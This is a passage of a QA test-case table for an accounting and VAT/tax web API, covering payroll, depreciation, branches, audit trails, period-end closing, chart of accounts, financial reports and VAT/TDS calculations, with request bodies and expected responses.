| TC-ACC-155 | Accounting | Depreciation run â€” monthly depreciation | Owner/Admin token | 1. POST /api/accounting/depreciation/run {"date":"2026-06-30","frequency":"monthly"} | 200, only June month depreciation calculated |
| TC-ACC-156 | Accounting | Payroll entry â€” salary journal entry | Owner/Admin token | 1. POST /api/accounting/payroll {"employeeId":"EMP-001","period":"2026-06","grossSalary":80000,"deductions":{"tds":5000,"pf":9600,"insurance":2000},"netPay":63400,"date":"2026-06-30"} | 200, payroll entry created with salary expense and liability splits |
| TC-ACC-157 | Accounting | Payroll entry â€” salary expense split to multiple accounts | Owner/Admin token | 1. POST /api/accounting/payroll {"employeeId":"EMP-001","period":"2026-06","components":[{"accountId":"ACC-SAL-001","amount":50000},{"accountId":"ACC-BONUS-001","amount":15000},{"accountId":"ACC-ALLOW-001","amount":15000}],"deductions":{"tds":5000,"pf":9600,"insurance":2000},"netPay":63400,"date":"2026-06-30"} | 200, payroll split across salary, bonus, and allowance accounts |
| TC-ACC-158 | Accounting | Payroll entry â€” missing employee | Owner/Admin token | 1. POST /api/accounting/payroll {"employeeId":"EMP-999","period":"2026-06","grossSalary":80000,"netPay":63400,"date":"2026-06-30"} | 404, "Employee EMP-999 not found" |
| TC-ACC-159 | Accounting | Payroll entry â€” duplicate period for employee | Owner/Admin token | 1. POST /api/accounting/payroll {"employeeId":"EMP-001","period":"2026-06","grossSalary":80000,"netPay":63400,"date":"2026-06-30"} where payroll already exists for this period | 400, "Payroll already processed for EMP-001 in period 2026-06" |
| TC-ACC-160 | Accounting | Payroll entry â€” bulk payroll | Owner/Admin token | 1. POST /api/accounting/payroll/bulk {"period":"2026-06","entries":[{"employeeId":"EMP-001","grossSalary":80000,"deductions":{"tds":5000,"pf":9600,"insurance":2000},"netPay":63400},{"employeeId":"EMP-002","grossSalary":120000,"deductions":{"tds":12000,"pf":14400,"insurance":3000},"netPay":90600}],"date":"2026-06-30"} | 200, all employee payrolls processed, summary returned |
| TC-ACC-161 | Accounting | Manufacturing entries â€” production cost | Owner/Admin token | 1. POST /api/accounting/manufacturing/entries {"productionOrderId":"PO-001","date":"2026-06-27","entries":[{"accountId":"ACC-RM-001","debit":500000},{"accountId":"ACC-WIP-001","credit":500000}],"description":"Raw material issued to production"} | 200, manufacturing entry created |
| TC-ACC-162 | Accounting | Manufacturing entries â€” finished goods transfer | Owner/Admin token | 1. POST /api/accounting/manufacturing/entries {"productionOrderId":"PO-001","date":"2026-06-28","entries":[{"accountId":"ACC-WIP-001","debit":800000},{"accountId":"ACC-FG-001","credit":800000}],"description":"Finished goods transfer"} | 200, WIP to finished goods entry created |
| TC-ACC-163 | Accounting | Manufacturing entries â€” cost variance | Owner/Admin token | 1. POST /api/accounting/manufacturing/entries {"productionOrderId":"PO-001","date":"2026-06-28","entries":[{"accountId":"ACC-FG-001","debit":750000},{"accountId":"ACC-WIP-001","credit":800000},{"accountId":"ACC-VAR-001","credit":50000}],"description":"Cost variance entry"} | 200, variance captured in variance account |
| TC-ACC-164 | Accounting | Manufacturing entries â€” invalid production order | Owner/Admin token | 1. POST /api/accounting/manufacturing/entries {"productionOrderId":"PO-999","entries":[{"accountId":"ACC-001","debit":1000},{"accountId":"ACC-002","credit":1000}],"date":"2026-06-27"} | 404, "Production order PO-999 not found" |
| TC-ACC-165 | Accounting | Post GRN to accounting | Owner/Admin token | 1. POST /api/accounting/operations/post-grn/GRN-001 {"date":"2026-06-27"} | 200, GRN posted, inventory and GRN clearing accounts updated |
| TC-ACC-166 | Accounting | Post GRN â€” already posted | Owner/Admin token | 1. POST /api/accounting/operations/post-grn/GRN-001 where GRN already posted | 400, "GRN GRN-001 is already posted to accounting" |
| TC-ACC-167 | Accounting | Post GRN â€” GRN not found | Owner/Admin token | 1. POST /api/accounting/operations/post-grn/GRN-999 | 404, "GRN GRN-999 not found" |
| TC-ACC-168 | Accounting | Post GDN to accounting | Owner/Admin token | 1. POST /api/accounting/operations/post-gdn/GDN-001 {"date":"2026-06-27"} | 200, GDN posted, COGS and inventory accounts updated |
| TC-ACC-169 | Accounting | Post GDN â€” already posted | Owner/Admin token | 1. POST /api/accounting/operations/post-gdn/GDN-001 where GDN already posted | 400, "GDN GDN-001 is already posted to accounting" |
| TC-ACC-170 | Accounting | Post GDN â€” GDN not found | Owner/Admin token | 1. POST /api/accounting/operations/post-gdn/GDN-999 | 404, "GDN GDN-999 not found" |
| TC-ACC-171 | Accounting | Dimension journal â€” branch-wise entry | Owner/Admin token | 1. POST /api/accounting/dimension-journal {"branchId":"BR-001","entries":[{"accountId":"ACC-001","debit":50000},{"accountId":"ACC-002","credit":50000}],"date":"2026-06-27","description":"Branch entry"} | 200, dimension journal entry created for BR-001 |
| TC-ACC-172 | Accounting | Dimension journal â€” invalid branch | Owner/Admin token | 1. POST /api/accounting/dimension-journal {"branchId":"BR-999","entries":[{"accountId":"ACC-001","debit":1000},{"accountId":"ACC-002","credit":1000}],"date":"2026-06-27"} | 404, "Branch BR-999 not found" |
| TC-ACC-173 | Accounting | Dimension journal â€” multi-branch report | Owner/Admin token | 1. GET /api/accounting/dimension-journal/report?fiscalYear=2026 | 200, entries grouped by branch with totals |
| TC-ACC-174 | Accounting | Branch creation | Admin token | 1. POST /api/accounting/branches {"name":"Kathmandu Central","code":"BR-KTM-001","address":"Durbar Marg, Kathmandu","phone":"01-4XXXXXX"} | 200, branch created with ID BR-001 |
| TC-ACC-175 | Accounting | Branch â€” duplicate code | Admin token | 1. POST /api/accounting/branches {"name":"Patan","code":"BR-KTM-001"} where code exists | 400, "Branch code BR-KTM-001 already exists" |
| TC-ACC-176 | Accounting | Branch trial balance | Owner/Admin token | 1. GET /api/accounting/branches/BR-001/trial-balance?fiscalYear=2026 | 200, trial balance specific to BR-001, sum(debits)=sum(credits) |
| TC-ACC-177 | Accounting | Branch P&L | Owner/Admin token | 1. GET /api/accounting/branches/BR-001/profit-loss?fiscalYear=2026 | 200, P&L for BR-001 branch only |
| TC-ACC-178 | Accounting | Branch P&L â€” consolidation across branches | Owner/Admin token | 1. GET /api/accounting/financials/profit-loss?fiscalYear=2026&consolidate=true | 200, consolidated P&L across all branches |
| TC-ACC-179 | Accounting | Audit trail for journal entries | Owner/Admin token | 1. GET /api/accounting/audit-trail?entity=journal_entry&entityId=JE-001 | 200, complete audit log: created, updated, posted, reversed timestamps and users |
| TC-ACC-180 | Accounting | Audit trail â€” all entries for date range | Owner/Admin token | 1. GET /api/accounting/audit-trail?startDate=2026-06-01&endDate=2026-06-30 | 200, all audit events in June 2026, paginated |
| TC-ACC-181 | Accounting | Audit trail â€” no changes on immutable posted entry | Owner/Admin token | 1. GET /api/accounting/audit-trail?entity=journal_entry&entityId=JE-001 (posted, no edits) | 200, audit log shows create and post events only |
| TC-ACC-182 | Accounting | Control account validation â€” AR sub-ledger matches GL | Owner/Admin token | 1. POST /api/accounting/validate/control-accounts {"accountId":"ACC-AR-001","date":"2026-06-30"} | 200, validation result: sub-ledger total = GL balance, "match": true |
| TC-ACC-183 | Accounting | Control account validation â€” mismatch detected | Owner/Admin token with corrupted sub-ledger | 1. POST /api/accounting/validate/control-accounts {"accountId":"ACC-AR-001","date":"2026-06-30"} | 200, "match": false, "difference": amount, "gl_balance": X, "subledger_total": Y |
| TC-ACC-184 | Accounting | Control account validation â€” AP sub-ledger | Owner/Admin token | 1. POST /api/accounting/validate/control-accounts {"accountId":"ACC-AP-001","date":"2026-06-30"} | 200, AP control account validated |
| TC-ACC-185 | Accounting | Period-end closing procedure â€” full close | Admin token | 1. POST /api/accounting/period-end-close {"fiscalYear":"2026","period":"06","steps":["validate_control_accounts","run_depreciation","accrue_expenses","reverse_accruals","close_period"]} | 200, all steps executed, summary of each step result returned |
| TC-ACC-186 | Accounting | Period-end closing â€” step fails (control account mismatch) | Admin token | 1. POST /api/accounting/period-end-close {"fiscalYear":"2026","period":"06","steps":["validate_control_accounts","close_period"]} where control account mismatches | 200, validate step returns failure, close_period not executed |
| TC-ACC-187 | Accounting | Period-end closing â€” partial completion | Admin token | 1. POST /api/accounting/period-end-close {"fiscalYear":"2026","period":"06","steps":["run_depreciation"]} | 200, only depreciation step executed |
| TC-ACC-188 | Accounting | Period-end closing â€” close without validation when forced | Admin token | 1. POST /api/accounting/period-end-close {"fiscalYear":"2026","period":"06","steps":["close_period"],"force":true} | 200, period closed despite pending validations |
| TC-ACC-189 | Accounting | Period-end closing â€” reopen period after close | Admin token | 1. POST /api/accounting/periods/reopen {"period":"2026-06"} | 200, period reopened for adjustments |
| TC-ACC-190 | Accounting | Inventory adjustment accounting | Owner/Admin token | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-INV-ADJ-001","debit":25000},{"accountId":"ACC-INV-001","credit":25000}],"date":"2026-06-27","description":"Inventory write-off adjustment","type":"inventory_adjustment"} | 200, inventory adjustment entry created |
| TC-ACC-191 | Accounting | Deferred revenue recognition | Owner/Admin token | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-DEF-REV-001","debit":100000},{"accountId":"ACC-REV-001","credit":100000}],"date":"2026-06-27","description":"Monthly revenue recognition from deferred","reference":"SUB-001"} | 200, deferred revenue recognized |
| TC-ACC-192 | Accounting | Deferred revenue â€” schedule-based recognition | Owner/Admin token | 1. POST /api/accounting/deferred-revenue/recognize {"subscriptionId":"SUB-001","date":"2026-06-30"} | 200, portion of deferred revenue recognized per schedule |
| TC-ACC-193 | Accounting | Deferred revenue â€” exceed remaining deferred | Owner/Admin token | 1. POST /api/accounting/deferred-revenue/recognize {"subscriptionId":"SUB-001","amount":999999,"date":"2026-06-30"} where remaining deferred is 50000 | 400, "Recognition amount 999999 exceeds remaining deferred revenue 50000" |
| TC-ACC-194 | Accounting | Prepayment amortization | Owner/Admin token | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-EXP-001","debit":25000},{"accountId":"ACC-PREPAID-001","credit":25000}],"date":"2026-06-27","description":"Monthly amortization of prepaid insurance"} | 200, prepayment amortized |
| TC-ACC-195 | Accounting | Prepayment amortization â€” automatic schedule | Owner/Admin token | 1. POST /api/accounting/prepayments/amortize {"prepaymentId":"PRE-001","date":"2026-06-30"} | 200, automatic amortization entry per schedule |
| TC-ACC-196 | Accounting | Prepayment amortization â€” full amortization | Owner/Admin token | 1. POST /api/accounting/prepayments/amortize {"prepaymentId":"PRE-001","date":"2026-06-30"} where all months already amortized | 400, "Prepayment PRE-001 is already fully amortized" |
| TC-ACC-197 | Accounting | Accrual reversal | Owner/Admin token | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-EXP-ACCRUAL-001","debit":50000},{"accountId":"ACC-EXP-001","credit":50000}],"date":"2026-07-01","description":"Automatic reversal of June accrual","isReversal":true,"originalEntryId":"JE-050"} | 200, accrual reversed in next period |
| TC-ACC-198 | Accounting | Accrual reversal â€” auto-reversal on period open | Owner/Admin token | 1. POST /api/accounting/periods/open {"period":"2026-07"} with pending accruals | 200, opening period triggers automatic reversal entries |
| TC-ACC-199 | Accounting | Accrual creation at period end | Owner/Admin token | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-EXP-001","debit":75000},{"accountId":"ACC-EXP-ACCRUAL-001","credit":75000}],"date":"2026-06-30","description":"June electricity bill accrual"} | 200, period-end accrual entry created |
| TC-ACC-200 | Accounting | Chart of accounts â€” create new account | Owner/Admin token | 1. POST /api/accounting/accounts {"name":"Petty Cash","code":"10005","type":"asset","subtype":"current_asset","parentId":"ACC-CASH-001","description":"Office petty cash"} | 200, account ACC-PC-001 created |
| TC-ACC-201 | Accounting | Chart of accounts â€” duplicate code | Owner/Admin token | 1. POST /api/accounting/accounts {"name":"Duplicate","code":"10001","type":"asset"} where code exists | 400, "Account code 10001 already exists" |
| TC-ACC-202 | Accounting | Chart of accounts â€” invalid account type | Owner/Admin token | 1. POST /api/accounting/accounts {"name":"Test","code":"99999","type":"invalid"} | 400, "Invalid account type. Must be asset, liability, equity, revenue, or expense" |
| TC-ACC-203 | Accounting | Chart of accounts â€” create with parent | Owner/Admin token | 1. POST /api/accounting/accounts {"name":"Office Furniture","code":"15002","type":"asset","subtype":"non_current","parentId":"ACC-FA-001"} | 200, account created under Fixed Assets parent |
| TC-ACC-204 | Accounting | Chart of accounts â€” create with invalid parent | Owner/Admin token | 1. POST /api/accounting/accounts {"name":"Orphan","code":"99998","type":"asset","parentId":"ACC-INVALID"} | 404, "Parent account not found" |
| TC-ACC-205 | Accounting | Chart of accounts â€” list all accounts | Owner/Admin token | 1. GET /api/accounting/accounts?workspaceId=ws-001 | 200, hierarchical chart of accounts returned |
| TC-ACC-206 | Accounting | Chart of accounts â€” activate account | Owner/Admin token | 1. PATCH /api/accounting/accounts/ACC-099 {"isActive":true} | 200, account activated |
| TC-ACC-207 | Accounting | Chart of accounts â€” deactivate account with balance | Owner/Admin token | 1. PATCH /api/accounting/accounts/ACC-001 {"isActive":false} where ACC-001 has non-zero balance | 400, "Cannot deactivate account with non-zero balance" |
| TC-ACC-208 | Accounting | Chart of accounts â€” deactivate account without balance | Owner/Admin token | 1. PATCH /api/accounting/accounts/ACC-ZERO {"isActive":false} where balance is zero | 200, account deactivated |
| TC-ACC-209 | Accounting | Report â€” trial balance export to PDF | Owner/Admin token | 1. GET /api/accounting/reports/trial-balance/export?format=pdf&fiscalYear=2026 | 200, Content-Type application/pdf, PDF file returned |
| TC-ACC-210 | Accounting | Report â€” trial balance export to CSV | Owner/Admin token | 1. GET /api/accounting/reports/trial-balance/export?format=csv&fiscalYear=2026 | 200, Content-Type text/csv, CSV file returned with headers |
| TC-ACC-211 | Accounting | Report â€” general ledger export to PDF | Owner/Admin token | 1. GET /api/accounting/reports/general-ledger/export?format=pdf&fiscalYear=2026 | 200, PDF of general ledger |
| TC-ACC-212 | Accounting | Report â€” general ledger export to Excel | Owner/Admin token | 1. GET /api/accounting/reports/general-ledger/export?format=xlsx&fiscalYear=2026 | 200, Content-Type application/vnd.openxmlformats-officedocument.spreadsheetml.sheet |
| TC-ACC-213 | Accounting | Report â€” aged receivables | Owner/Admin token | 1. GET /api/accounting/reports/aged-receivables?asOf=2026-06-30 | 200, aging buckets 0-30, 31-60, 61-90, 91-365, 365+ with amounts |
| TC-ACC-214 | Accounting | Report â€” aged payables | Owner/Admin token | 1. GET /api/accounting/reports/aged-payables?asOf=2026-06-30 | 200, vendor-wise aging with outstanding amounts |
| TC-ACC-215 | Accounting | Report â€” account activity summary | Owner/Admin token | 1. GET /api/accounting/reports/account-activity/ACC-001?fiscalYear=2026 | 200, monthly debit/credit summary for account |
| TC-ACC-216 | Accounting | POST /api/accounting/journal-entries with tags metadata | Owner/Admin token | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":1000},{"accountId":"ACC-002","credit":1000}],"date":"2026-06-27","description":"Tagged","tags":["audit","tax-relevant"]} | 200, tags persisted in journal entry metadata |
| TC-ACC-217 | Accounting | POST /api/accounting/journal-entries with auto-generated number | Owner/Admin token | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":1000},{"accountId":"ACC-002","credit":1000}],"date":"2026-06-27","description":"Auto number"} | 200, entry.number auto-generated as JE-2026-0001 format |
| TC-ACC-218 | Accounting | POST /api/accounting/journal-entries with manual number | Owner/Admin token | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":1000},{"accountId":"ACC-002","credit":1000}],"date":"2026-06-27","description":"Manual number","number":"JE-MANUAL-001"} | 200, custom number accepted |
| TC-ACC-219 | Accounting | POST /api/accounting/journal-entries with duplicate manual number | Owner/Admin token | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":1000},{"accountId":"ACC-002","credit":1000}],"date":"2026-06-27","description":"Duplicate","number":"JE-MANUAL-001"} where number exists | 400, "Journal entry number JE-MANUAL-001 already exists" |
| TC-ACC-220 | Accounting | GET /api/accounting/journal-entries list with filters | Owner/Admin token | 1. GET /api/accounting/journal-entries?fiscalYear=2026&status=Posted&accountId=ACC-001 | 200, filtered list of posted entries for ACC-001 |
| TC-ACC-221 | Accounting | GET /api/accounting/journal-entries with date range filter | Owner/Admin token | 1. GET /api/accounting/journal-entries?startDate=2026-06-01&endDate=2026-06-30 | 200, all entries in June 2026 |
| TC-ACC-222 | Accounting | GET /api/accounting/journal-entries with pagination | Owner/Admin token | 1. GET /api/accounting/journal-entries?page=2&limit=10 | 200, page 2 with 10 entries, total pages in metadata |
| TC-ACC-223 | Accounting | GET /api/accounting/journal-entries/{id} single entry | Owner/Admin token | 1. GET /api/accounting/journal-entries/JE-001 | 200, full journal entry with line items |
| TC-ACC-224 | Accounting | GET /api/accounting/journal-entries/{id} not found | Owner/Admin token | 1. GET /api/accounting/journal-entries/JE-999 | 404, "Journal entry JE-999 not found" |
| TC-ACC-225 | Accounting | POST /api/accounting/vouchers with attachment | Owner/Admin token | 1. POST /api/accounting/vouchers {"type":"payment","payee":"Vendor","amount":25000,"accountId":"ACC-BNK-001","paymentMode":"bank","attachment":"base64-encoded-image"} | 200, voucher created with attachment reference |
| TC-ACC-226 | Accounting | POST /api/accounting/accounts with opening balance | Owner/Admin token | 1. POST /api/accounting/accounts {"name":"Opening Balance Equity","code":"30001","type":"equity","openingBalance":100000,"openingBalanceDate":"2026-01-01"} | 200, account created with opening balance entry |
| TC-ACC-227 | Accounting | POST /api/accounting/close-period twice | Admin token | 1. POST /api/accounting/close-period {"period":"2026-06"} where already closed | 400, "Period 2026-06 is already closed" |
| TC-ACC-228 | Accounting | POST /api/accounting/cost-centers with parent hierarchy | Owner/Admin token | 1. POST /api/accounting/cost-centers {"name":"Digital Marketing","code":"CC-MKT-DIG-001","parentId":"CC-001"} | 200, child cost center created under CC-001 |
| TC-ACC-229 | Accounting | POST /api/accounting/cost-centers invalid parent | Owner/Admin token | 1. POST /api/accounting/cost-centers {"name":"Orphan CC","code":"CC-ORPHAN","parentId":"CC-INVALID"} | 404, "Parent cost center CC-INVALID not found" |
| TC-ACC-230 | Accounting | POST /api/accounting/budgets with quarterly period | Owner/Admin token | 1. POST /api/accounting/budgets {"accountId":"ACC-REV-001","fiscalYear":"2026","amount":5000000,"period":"quarterly","q1":1250000,"q2":1250000,"q3":1250000,"q4":1250000} | 200, quarterly budget created |
| TC-ACC-231 | Accounting | POST /api/accounting/budgets quarterly allocation total mismatch | Owner/Admin token | 1. POST /api/accounting/budgets {"accountId":"ACC-REV-001","fiscalYear":"2026","amount":5000000,"period":"quarterly","q1":1000000,"q2":1000000,"q3":1000000,"q4":1000000} | 400, "Quarterly allocations must sum to total budget amount" |
| TC-ACC-232 | Accounting | GET /api/accounting/audit-trail pagination | Owner/Admin token | 1. GET /api/accounting/audit-trail?entity=journal_entry&page=1&limit=50 | 200, paginated audit trail entries |
| TC-ACC-233 | Accounting | GET /api/accounting/audit-trail user filter | Owner/Admin token | 1. GET /api/accounting/audit-trail?userId=usr-001&startDate=2026-06-01 | 200, audit events by specific user |
| TC-ACC-234 | Accounting | POST /api/accounting/fixed-assets with image attachment | Owner/Admin token | 1. POST /api/accounting/fixed-assets {"name":"Server Rack","cost":2000000,"purchaseDate":"2026-06-01","usefulLifeYears":10,"depreciationMethod":"straight-line","image":"base64-photo"} | 200, asset with image stored |
| TC-ACC-235 | Accounting | POST /api/accounting/fixed-assets with location details | Owner/Admin token | 1. POST /api/accounting/fixed-assets {"name":"Printer","cost":45000,"purchaseDate":"2026-06-15","usefulLifeYears":5,"location":"Floor 2, Room 201"} | 200, location metadata stored |
| TC-ACC-236 | Accounting | POST /api/accounting/ecl/provisions with manual override | Owner/Admin token | 1. POST /api/accounting/ecl/provisions {"date":"2026-06-30","method":"manual","manualProvisions":[{"accountId":"ACC-REC-001","provision":25000,"reason":"Specific customer risk"}]} | 200, manual ECL provision applied |
| TC-ACC-237 | Accounting | POST /api/accounting/ecl/provisions manual exceed receivable | Owner/Admin token | 1. POST /api/accounting/ecl/provisions {"date":"2026-06-30","method":"manual","manualProvisions":[{"accountId":"ACC-REC-001","provision":999999}]} where receivable is 100000 | 400, "Manual provision exceeds receivable balance" |
| TC-ACC-238 | Accounting | POST /api/accounting/payroll with zero net pay | Owner/Admin token | 1. POST /api/accounting/payroll {"employeeId":"EMP-001","period":"2026-06","grossSalary":50000,"deductions":{"tds":50000},"netPay":0,"date":"2026-06-30"} | 200, payroll entry with zero net pay created |
| TC-ACC-239 | Accounting | POST /api/accounting/manufacturing/entries with cost center | Owner/Admin token | 1. POST /api/accounting/manufacturing/entries {"productionOrderId":"PO-001","date":"2026-06-27","entries":[{"accountId":"ACC-RM-001","debit":300000},{"accountId":"ACC-WIP-001","credit":300000}],"costCenterId":"CC-MFG-001"} | 200, manufacturing entry allocated to cost center |
| TC-ACC-240 | Accounting | POST /api/accounting/operations/post-grn with cost allocation | Owner/Admin token | 1. POST /api/accounting/operations/post-grn/GRN-001 {"date":"2026-06-27","costAllocation":[{"accountId":"ACC-FREIGHT-001","amount":5000},{"accountId":"ACC-INSURANCE-001","amount":2000}]} | 200, GRN posted with landed cost allocation |
| TC-ACC-241 | Accounting | POST /api/accounting/operations/post-gdn with zero quantity | Owner/Admin token | 1. POST /api/accounting/operations/post-gdn/GDN-001 {"date":"2026-06-27"} where GDN has zero quantity items | 400, "GDN has items with zero quantity" |
| TC-ACC-242 | Accounting | POST /api/accounting/branches with head office flag | Admin token | 1. POST /api/accounting/branches {"name":"Head Office","code":"BR-HO-001","isHeadOffice":true} | 200, head office branch created, only one allowed |
| TC-ACC-243 | Accounting | POST /api/accounting/branches second head office | Admin token | 1. POST /api/accounting/branches {"name":"Second HO","code":"BR-HO-002","isHeadOffice":true} where head office already exists | 400, "Only one head office branch allowed" |
| TC-ACC-244 | Accounting | GET /api/accounting/branches/BR-001/balance-sheet | Owner/Admin token | 1. GET /api/accounting/branches/BR-001/balance-sheet?fiscalYear=2026 | 200, branch-specific balance sheet |
| TC-ACC-245 | Accounting | POST /api/accounting/dimension-journal with multiple dimensions | Owner/Admin token | 1. POST /api/accounting/dimension-journal {"branchId":"BR-001","costCenterId":"CC-001","projectId":"PJ-001","entries":[{"accountId":"ACC-001","debit":50000},{"accountId":"ACC-002","credit":50000}],"date":"2026-06-27"} | 200, multi-dimensional journal entry created |
| TC-ACC-246 | Accounting | POST /api/accounting/journal-entries bulk creation | Owner/Admin token | 1. POST /api/accounting/journal-entries/bulk {"entries":[{"date":"2026-06-27","description":"Entry 1","lines":[{"accountId":"ACC-001","debit":1000},{"accountId":"ACC-002","credit":1000}]},{"date":"2026-06-27","description":"Entry 2","lines":[{"accountId":"ACC-003","debit":2000},{"accountId":"ACC-004","credit":2000}]}]} | 200, both entries created, results array returned |
| TC-ACC-247 | Accounting | POST /api/accounting/journal-entries bulk â€” one fails, all rollback | Owner/Admin token | 1. POST /api/accounting/journal-entries/bulk {"entries":[{"date":"2026-06-27","description":"Good","lines":[{"accountId":"ACC-001","debit":1000},{"accountId":"ACC-002","credit":1000}]},{"date":"2026-06-27","description":"Bad","lines":[{"accountId":"ACC-INVALID","debit":500}]}]} | 400, all entries rolled back, no partial creation |
| TC-ACC-248 | Accounting | GET /api/accounting/financials/ratios | Owner/Admin token | 1. GET /api/accounting/financials/ratios?fiscalYear=2026 | 200, current ratio, quick ratio, debt-to-equity, ROE, ROA returned |
| TC-ACC-249 | Accounting | GET /api/accounting/financials/ratios â€” zero equity division | Owner/Admin token with zero equity | 1. GET /api/accounting/financials/ratios?fiscalYear=2026 | 200, debt-to-equity returns null or "N/A" when equity is zero |
| TC-ACC-250 | Accounting | GET /api/accounting/financials/comparative (year-over-year) | Owner/Admin token | 1. GET /api/accounting/financials/comparative?baseYear=2025&targetYear=2026 | 200, side-by-side comparison of P&L and balance sheet with variance |

---

## VAT & Tax â€” 100 Test Cases

| TC ID | Module | Description | Precondition | Test Steps | Expected Result |
|-------|--------|-------------|--------------|------------|-----------------|
| TC-TAX-001 | VAT & Tax | VAT calculation at 13% on sales invoice | Owner/Admin token with taxable sale | 1. POST /api/sales/invoices {"customerId":"CUST-001","items":[{"productId":"PROD-001","quantity":10,"rate":1000,"taxRate":13}],"date":"2026-06-27"} | 200, subtotal=10000, VAT=1300, grandTotal=11300 |
| TC-TAX-002 | VAT & Tax | VAT calculation at 13% on purchase bill | Owner/Admin token with taxable purchase | 1. POST /api/purchases/bills {"vendorId":"VEND-001","items":[{"productId":"PROD-002","quantity":5,"rate":2000,"taxRate":13}],"date":"2026-06-27"} | 200, subtotal=10000, VAT=1300, grandTotal=11300 |
| TC-TAX-003 | VAT & Tax | VAT on sales return (credit note) | Owner/Admin token | 1. POST /api/sales/credit-notes {"invoiceId":"INV-001","items":[{"productId":"PROD-001","quantity":2,"rate":1000,"taxRate":13}],"reason":"Damaged goods","date":"2026-06-28"} | 200, credit amount=2000, VAT credit=260, total credit=2260 |
| TC-TAX-004 | VAT & Tax | VAT on purchase return (debit note) | Owner/Admin token | 1. POST /api/purchases/debit-notes {"billId":"BILL-001","items":[{"productId":"PROD-002","quantity":1,"rate":2000,"taxRate":13}],"reason":"Defective","date":"2026-06-28"} | 200, debit amount=2000, VAT debit=260, total debit=2260 |
| TC-TAX-005 | VAT & Tax | TDS calculation at applicable rate on payment | Owner/Admin token | 1. POST /api/purchases/bills {"vendorId":"VEND-001","items":[{"productId":"PROD-003","quantity":1,"rate":100000,"taxRate":0,"tdsApplicable":true,"tdsRate":1.5}],"date":"2026-06-27"} | 200, TDS=1500, netPayable=98500 |
| TC-TAX-006 | VAT & Tax | TDS deduction on payment voucher | Owner/Admin token | 1. POST /api/accounting/vouchers {"type":"payment","payee":"Vendor A","amount":98500,"accountId":"ACC-BNK-001","tdsDeduction":1500,"tdsAccountId":"ACC-TDS-PAY-001","paymentMode":"bank"} | 200, payment voucher created, TDS liability recorded |
| TC-TAX-007 | VAT & Tax | TDS certificate generation | Owner/Admin token | 1. GET /api/tax/tds/certificate?vendorId=VEND-001&fiscalYear=2026 | 200, TDS certificate with all deductions, total amount, PAN details |
| TC-TAX-008 | VAT & Tax | TDS certificate â€” no deductions | Owner/Admin token | 1. GET /api/tax/tds/certificate?vendorId=VEND-002&fiscalYear=2026 (no TDS) | 200, certificate shows zero deductions, "No TDS deducted" |
| TC-TAX-009 | VAT & Tax | VAT return generation â€” sales summary | Owner/Admin token | 1. GET /api/tax/vat/return?fiscalYear=2026&period=06&type=sales | 200, sales summary with taxable sales, VAT charged, exempt sales |
| TC-TAX-010 | VAT & Tax | VAT return generation â€” purchase summary | Owner/Admin token | 1. GET /api/tax/vat/return?fiscalYear=2026&period=06&type=purchases | 200, purchase summary with input VAT, exempt purchases |
| TC-TAX-011 | VAT & Tax | VAT return â€” net VAT payable | Owner/Admin token | 1. GET /api/tax/vat/return?fiscalYear=2026&period=06 | 200, output VAT - input VAT = net payable (or refund) |
| TC-TAX-012 | VAT & Tax | VAT return â€” refund scenario | Owner/Admin token with purchases > sales | 1. GET /api/tax/vat/return?fiscalYear=2026&period=06 | 200, net VAT is negative, refund amount shown |
| TC-TAX-013 | VAT & Tax | Zero-rated VAT items (export) | Owner/Admin token | 1. POST /api/sales/invoices {"customerId":"CUST-EXP-001","items":[{"productId":"PROD-EXP-001","quantity":100,"rate":500,"taxRate":0,"taxType":"zero_rated"}],"date":"2026-06-27"} | 200, VAT=0, invoice marked as zero-rated export |
| TC-TAX-014 | VAT & Tax | Exempt VAT items (basic necessities) | Owner/Admin token | 1. POST /api/sales/invoices {"customerId":"CUST-001","items":[{"productId":"PROD-EXEMPT-001","quantity":10,"rate":200,"taxRate":0,"taxType":"exempt"}],"date":"2026-06-27"} | 200, VAT=0, invoice marked as exempt |
| TC-TAX-015 | VAT & Tax | VAT rounding â€” paise to nearest rupee | Owner/Admin token | 1. POST /api/sales/invoices {"customerId":"CUST-001","items":[{"productId":"PROD-001","quantity":1,"rate":99.23,"taxRate":13}]} | 200, VAT=12.90 (99.23*0.13=12.8999), grand total 112.13 |
| TC-TAX-016 | VAT & Tax | Tax invoice format validation â€” all required fields | Owner/Admin token | 1. GET /api/sales/invoices/INV-001/print?format=tax-invoice | 200, invoice contains: businessName, PAN, VAT reg, customer details, itemized list, tax breakup, grand total in words |
| TC-TAX-017 | VAT & Tax | Tax invoice â€” missing PAN field | Owner/Admin token with workspace missing PAN | 1. GET /api/sales/invoices/INV-001/print?format=tax-invoice | 200, warning "Business PAN not configured" displayed on invoice |
| TC-TAX-018 | VAT & Tax | Tax invoice â€” missing VAT registration | Owner/Admin token with workspace missing VAT reg | 1. GET /api/sales/invoices/INV-001/print?format=tax-invoice | 200, warning "VAT registration number not configured" |
| TC-TAX-019 | VAT & Tax | Tax report by period â€” monthly | Owner/Admin token | 1. GET /api/tax/reports?type=vat&period=monthly&fiscalYear=2026&month=06 | 200, June 2026 tax report with output VAT, input VAT, net payable |
| TC-TAX-020 | VAT & Tax | Tax report by period â€” quarterly | Owner/Admin token | 1. GET /api/tax/reports?type=vat&period=quarterly&fiscalYear=2026&quarter=2 | 200, Q2 2026 consolidated tax report |
| TC-TAX-021 | VAT & Tax | Tax report by period â€” annual | Owner/Admin token | 1. GET /api/tax/reports?type=vat&period=annual&fiscalYear=2026 | 200, annual VAT summary |
| TC-TAX-022 | VAT & Tax | Tax rate change mid-period â€” old rate still applies to old transactions | Owner/Admin token | 1. POST /api/tax/rates {"productId":"PROD-001","oldRate":13,"newRate":15,"effectiveDate":"2026-06-15"} then GET invoice created before effective date | 200, invoice before Jun 15 uses 13%, invoice after Jun 15 uses 15% |
